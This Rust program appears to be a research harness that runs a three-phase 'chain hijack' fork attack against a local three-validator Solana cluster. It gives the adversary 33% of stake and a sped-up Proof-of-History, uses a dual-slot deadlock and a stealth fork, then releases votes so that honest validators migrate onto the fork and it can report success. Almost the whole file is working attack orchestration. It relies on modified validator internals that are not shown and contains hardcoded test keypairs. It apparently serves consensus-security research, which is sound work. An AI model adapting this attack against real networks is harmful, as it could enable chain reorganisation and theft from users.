//! Chain Hijack Attack — End-to-end execution runner.
//!
//! Orchestrates a three-phase fork attack against a 3-validator Solana
//! deployment. The adversary uses an asymmetric Proof-of-History speedup
//! (κ ≥ 1, configurable via `SOLANA_FORK_POH_SPEEDUP`) to extend a stealth
//! fork ("chain C") past the honest cluster's wall-clock progress, then
//! releases adversarial votes to migrate the honest validators onto chain C.
//!
//! Stake split (matching the §5 hijack precondition in the paper):
//!   adversary  = 33 %
//!   honest H1  = 35 %
//!   honest H2  = 32 %
//!
//! Phases:
//!   1.  Sibling dual-slot deadlock at slot 98 / 99 (attacker abstains)
//!   2.  Stealth chain C extension under slot 99, accelerated by κ
//!   3.  Adversarial vote release on chain C tip; honest migration
use {
    crossbeam_channel::unbounded,
    log::*,
    solana_clock::{Slot, DEFAULT_SLOTS_PER_EPOCH},
    solana_core::validator::ValidatorConfig,
    solana_keypair::Keypair,
    solana_ledger::leader_schedule::FixedSchedule,
    solana_local_cluster::{
        integration_tests::{create_custom_leader_schedule, open_blockstore, restore_tower},
        local_cluster::{ClusterConfig, LocalCluster, DEFAULT_MINT_LAMPORTS},
    },
    solana_pubkey::Pubkey,
    solana_signer::Signer,
    solana_streamer::socket::SocketAddrSpace,
    solana_turbine::broadcast_stage::{
        broadcast_dual_slot_run::{BroadcastDualSlotConfig, DualSlotPartition},
        BroadcastStageType,
    },
    std::{
        collections::HashSet,
        path::Path,
        sync::Arc,
        thread::sleep,
        time::{Duration, Instant},
    },
};

const RUST_LOG_FILTER: &str =
    "error,solana_turbine::broadcast_stage::broadcast_dual_slot_run=info,\
     solana_core::replay_stage=info,solana_core::consensus::fork_choice=info,\
     solana_local_cluster=info,local_cluster=info,\
     solana_ledger::blockstore_processor=warn,solana_entry=warn,run_attack=info";

fn root_in_tower(tower_path: &Path, node_pubkey: &Pubkey) -> Option<Slot> {
    restore_tower(tower_path, node_pubkey).map(|tower| tower.root())
}

fn main() {
    solana_logger::setup_with_default(RUST_LOG_FILTER);
    info!("🚀 Chain hijack attack — end-to-end execution");

    // ---- Stake split (paper §5 hijack precondition) -------------------------
    let attacker_stake = 330u64;
    let h1_stake = 350u64;
    let h2_stake = 320u64;
    let node_stakes = vec![attacker_stake, h1_stake, h2_stake];

    let validator_keypairs = vec![
        (
            Arc::new(Keypair::from_base58_string(
                "28bN3xyvrP4E8LwEgtLjhnkb7cY4amQb6DrYAbAYjgRV4GAGgkVM2K7wnxnAS7WDneuavza7x21MiafLu1HkwQt4",
            )),
            true,
        ),
        (
            Arc::new(Keypair::from_base58_string(
                "2saHBBoTkLMmttmPQP8KfBkcCw45S5cwtV3wTdGCscRC8uxdgvHxpHiWXKx4LvJjNJtnNcbSv5NdheokFFqnNDt8",
            )),
            true,
        ),
        (
            Arc::new(Keypair::from_base58_string(
                "4mx9yoFBeYasDKBGDWCTWGJdWuJCKbgqmuP8bN9umybCh5Jzngw7KQxe99Rf5uzfyzgba1i65rJW4Wqk7Ab5S8ye",
            )),
            true,
        ),
    ];
    let validator_pubkeys: Vec<Pubkey> = validator_keypairs
        .iter()
        .map(|(kp, _)| kp.pubkey())
        .collect();
    let (attacker_id, h1_id, h2_id) =
        (validator_pubkeys[0], validator_pubkeys[1], validator_pubkeys[2]);

    info!("attacker={} h1={} h2={}", attacker_id, h1_id, h2_id);

    // Register adversary identity BEFORE cluster bootstrap so each Validator's
    // PohRecorder picks up `is_attacker_node` at construction time.
    solana_core::replay_stage::set_fork_attacker(attacker_id);

    // Adversary PoH speedup. Default κ=4 (200 ms/slot vs nominal 400 ms).
    // Override via env: SOLANA_FORK_POH_SPEEDUP=N
    let kappa = std::env::var("SOLANA_FORK_POH_SPEEDUP")
        .unwrap_or_else(|_| "4".to_string());
    std::env::set_var("SOLANA_FORK_POH_SPEEDUP", &kappa);
    info!("Adversary PoH speedup κ = {}", kappa);

    // Phase 1 dual-slot routing config: slot 98 → H1 group, slot 99 → H2 group.
    let (dual_slot_sender, _dual_slot_receiver) = unbounded();
    let dual_slot_config = BroadcastDualSlotConfig {
        partition: DualSlotPartition::GroupPubkeys {
            group_a: vec![h1_id],
            group_b: vec![h2_id],
        },
        dual_slot_sender: Some(dual_slot_sender),
    };

    // Pin leader schedule:
    //   windows  0..23   alternating H1/H2 (pre-fork)
    //   window   24      adversary (the dual-slot Phase 1 window)
    //   windows  25+     round-robin H1/H2/adversary (so chain C can grow)
    let mut schedule_entries: Vec<(Pubkey, usize)> = Vec::new();
    for i in 0..24 {
        let leader = if i % 2 == 0 { h1_id } else { h2_id };
        schedule_entries.push((leader, 4));
    }
    schedule_entries.push((attacker_id, 4)); // window 24 = slots 96-99
    let already_assigned: usize = 25 * 4;
    let remaining = (DEFAULT_SLOTS_PER_EPOCH as usize).saturating_sub(already_assigned);
    let rot = [h1_id, h2_id, attacker_id];
    let mut iter_i = 0usize;
    let mut filled = 0usize;
    while filled < remaining {
        let take = (remaining - filled).min(4);
        schedule_entries.push((rot[iter_i % rot.len()], take));
        filled += take;
        iter_i += 1;
    }
    let leader_schedule = Arc::new(create_custom_leader_schedule(schedule_entries.into_iter()));

    let mut attacker_config = ValidatorConfig::default_for_test();
    attacker_config.broadcast_stage_type = BroadcastStageType::BroadcastDualSlot(dual_slot_config);
    attacker_config.fixed_leader_schedule = Some(FixedSchedule {
        leader_schedule: leader_schedule.clone(),
    });
    let mut h1_cfg = ValidatorConfig::default_for_test();
    h1_cfg.fixed_leader_schedule = Some(FixedSchedule {
        leader_schedule: leader_schedule.clone(),
    });
    let mut h2_cfg = ValidatorConfig::default_for_test();
    h2_cfg.fixed_leader_schedule = Some(FixedSchedule {
        leader_schedule: leader_schedule.clone(),
    });
    let validator_configs = vec![attacker_config, h1_cfg, h2_cfg];

    info!("Bootstrapping 3-validator cluster...");
    let cluster = LocalCluster::new(
        &mut ClusterConfig {
            mint_lamports: DEFAULT_MINT_LAMPORTS + node_stakes.iter().sum::<u64>(),
            validator_configs,
            node_stakes,
            validator_keys: Some(validator_keypairs),
            skip_warmup_slots: true,
            ..ClusterConfig::default()
        },
        SocketAddrSpace::Unspecified,
    );

    info!("Cluster active. Waiting for stabilization...");
    sleep(Duration::from_secs(20));

    // ====================================================================
    // Phase 1 — Sibling dual-slot deadlock at slot 98 / 99
    // ====================================================================
    info!("=== Phase 1 (sibling dual-slot deadlock) ===");
    std::env::set_var("SOLANA_FORK_TARGET_SLOT", "96");
    std::env::set_var("SOLANA_FORKING_STRATEGY", "abstain");
    std::env::set_var("SOLANA_FORK_ABSTAIN_LOCK_FORK", "99");
    std::env::set_var("SOLANA_FORK_FAST_POH", "1");
    solana_core::replay_stage::reset_phase2_state();
    sleep(Duration::from_secs(30));

    // ====================================================================
    // Phase 2 — Stealth chain C extension (κ-accelerated)
    // ====================================================================
    info!("=== Phase 2 (stealth chain C, attacker κ-PoH) ===");
    std::env::set_var("SOLANA_FORK_PHASE2_MIN_SLOT", "100");
    std::env::set_var("SOLANA_FORK_PHASE2_PARENT_SLOT", "99");
    let phase2_start = Instant::now();
    let phase2_wait = Duration::from_secs(45);
    sleep(phase2_wait);
    let phase2_duration = phase2_start.elapsed();

    // ---- Measurement: walk attacker's blockstore for chain C extension ----
    let attacker_ledger = cluster.ledger_path(&attacker_id);
    let h1_ledger = cluster.ledger_path(&h1_id);
    let h2_ledger = cluster.ledger_path(&h2_id);
    let lookup_leader = |slot: Slot| -> Pubkey {
        let window = (slot / 4) as usize;
        if window < 24 {
            if window % 2 == 0 {
                h1_id
            } else {
                h2_id
            }
        } else if window == 24 {
            attacker_id
        } else {
            let rot = [h1_id, h2_id, attacker_id];
            rot[(window - 25) % rot.len()]
        }
    };
    let attacker_chain_c_max: Slot = {
        let bs = open_blockstore(&attacker_ledger);
        let mut sub: HashSet<Slot> = HashSet::new();
        sub.insert(99);
        let mut last_attacker_slot: Slot = 0;
        for slot in 100..2000 {
            if let Ok(Some(meta)) = bs.meta(slot) {
                if let Some(p) = meta.parent_slot {
                    if sub.contains(&p) {
                        sub.insert(slot);
                        if lookup_leader(slot) == attacker_id {
                            last_attacker_slot = last_attacker_slot.max(slot);
                        }
                    }
                }
            }
        }
        last_attacker_slot
    };

    let (h1_honest_max_slot, h1_chain_c_seen, h1_chain_c_frozen, h1_total_max) = {
        let bs = open_blockstore(&h1_ledger);
        let mut sub99: HashSet<Slot> = HashSet::new();
        sub99.insert(99);
        let mut honest_max = 0u64;
        let mut total_max = 0u64;
        let mut chain_c_seen: Vec<Slot> = Vec::new();
        let mut chain_c_frozen: Vec<Slot> = Vec::new();
        for slot in 0..2000 {
            if let Ok(Some(meta)) = bs.meta(slot) {
                total_max = total_max.max(slot);
                if let Some(p) = meta.parent_slot {
                    if sub99.contains(&p) {
                        sub99.insert(slot);
                        if lookup_leader(slot) == attacker_id {
                            chain_c_seen.push(slot);
                            if meta.is_full() {
                                chain_c_frozen.push(slot);
                            }
                        }
                    }
                }
                if lookup_leader(slot) != attacker_id {
                    honest_max = honest_max.max(slot);
                }
            }
        }
        (honest_max, chain_c_seen, chain_c_frozen, total_max)
    };
    let h1_max_slot = h1_honest_max_slot;
    let h1_chain_c_max_seen = h1_chain_c_seen.iter().copied().max().unwrap_or(0);
    let h1_chain_c_max_frozen = h1_chain_c_frozen.iter().copied().max().unwrap_or(0);
    info!(
        "H1 blockstore: total_max={} honest_max={} chain_c_seen={} chain_c_frozen={} \
         (max_seen={} max_frozen={})",
        h1_total_max,
        h1_honest_max_slot,
        h1_chain_c_seen.len(),
        h1_chain_c_frozen.len(),
        h1_chain_c_max_seen,
        h1_chain_c_max_frozen
    );

    let chain_c_to_honest_ratio = if h1_max_slot > 0 {
        attacker_chain_c_max as f64 / h1_max_slot as f64
    } else {
        0.0
    };

    info!("=== PHASE 2 RESULTS ===");
    info!("phase2_duration_secs = {:.1}", phase2_duration.as_secs_f64());
    info!("attacker_chain_c_max_slot = {}", attacker_chain_c_max);
    info!("h1_observed_max_slot = {}", h1_max_slot);
    info!(
        "chain_c_tip / h1_max_slot = {:.3}  (>1.0 ⇒ adversary raced ahead)",
        chain_c_to_honest_ratio
    );

    // ====================================================================
    // Phase 3 — Adversarial vote release on chain C tip
    // ====================================================================
    info!("=== Phase 3 (vote release on chain C) ===");
    let pre_phase3_h1_root = root_in_tower(&h1_ledger, &h1_id).unwrap_or(0);
    let pre_phase3_h2_root = root_in_tower(&h2_ledger, &h2_id).unwrap_or(0);
    info!(
        "Pre-Phase-3 roots: H1={} H2={}",
        pre_phase3_h1_root, pre_phase3_h2_root
    );
    std::env::set_var("SOLANA_FORK_CHAIN_C_ROOT", "99");
    std::env::set_var("SOLANA_FORKING_STRATEGY", "vote_chain_c");
    sleep(Duration::from_secs(60));

    let post_phase3_h1_root = root_in_tower(&h1_ledger, &h1_id).unwrap_or(0);
    let post_phase3_h2_root = root_in_tower(&h2_ledger, &h2_id).unwrap_or(0);
    let post_phase3_attacker_root =
        root_in_tower(&attacker_ledger, &attacker_id).unwrap_or(0);
    info!(
        "Post-Phase-3 roots: attacker={} H1={} H2={}",
        post_phase3_attacker_root, post_phase3_h1_root, post_phase3_h2_root
    );

    // Trace H1's new root's parent chain to detect migration to subtree(99).
    let mut h1_root_lineage_hits_99 = false;
    let mut h1_root_lineage_hits_98 = false;
    {
        let bs = open_blockstore(&h1_ledger);
        let mut cur = post_phase3_h1_root;
        let mut steps = 0;
        while cur > 1 && steps < 600 {
            let Ok(Some(meta)) = bs.meta(cur) else { break };
            match meta.parent_slot {
                Some(99) => {
                    h1_root_lineage_hits_99 = true;
                    break;
                }
                Some(98) => {
                    h1_root_lineage_hits_98 = true;
                    break;
                }
                Some(p) => cur = p,
                None => break,
            }
            steps += 1;
        }
    }
    info!(
        "H1 root lineage: hits_99={} hits_98={}",
        h1_root_lineage_hits_99, h1_root_lineage_hits_98
    );

    let migrated = post_phase3_h1_root > pre_phase3_h1_root && h1_root_lineage_hits_99;
    if migrated {
        info!(
            "✅ HIJACK SUCCESS: H1 migrated to subtree(99). root {} → {} via 99",
            pre_phase3_h1_root, post_phase3_h1_root
        );
        std::process::exit(0);
    } else {
        error!(
            "❌ Hijack did not complete: H1 root advance={} lineage_99={} lineage_98={}",
            post_phase3_h1_root.saturating_sub(pre_phase3_h1_root),
            h1_root_lineage_hits_99,
            h1_root_lineage_hits_98
        );
        std::process::exit(1);
    }
}
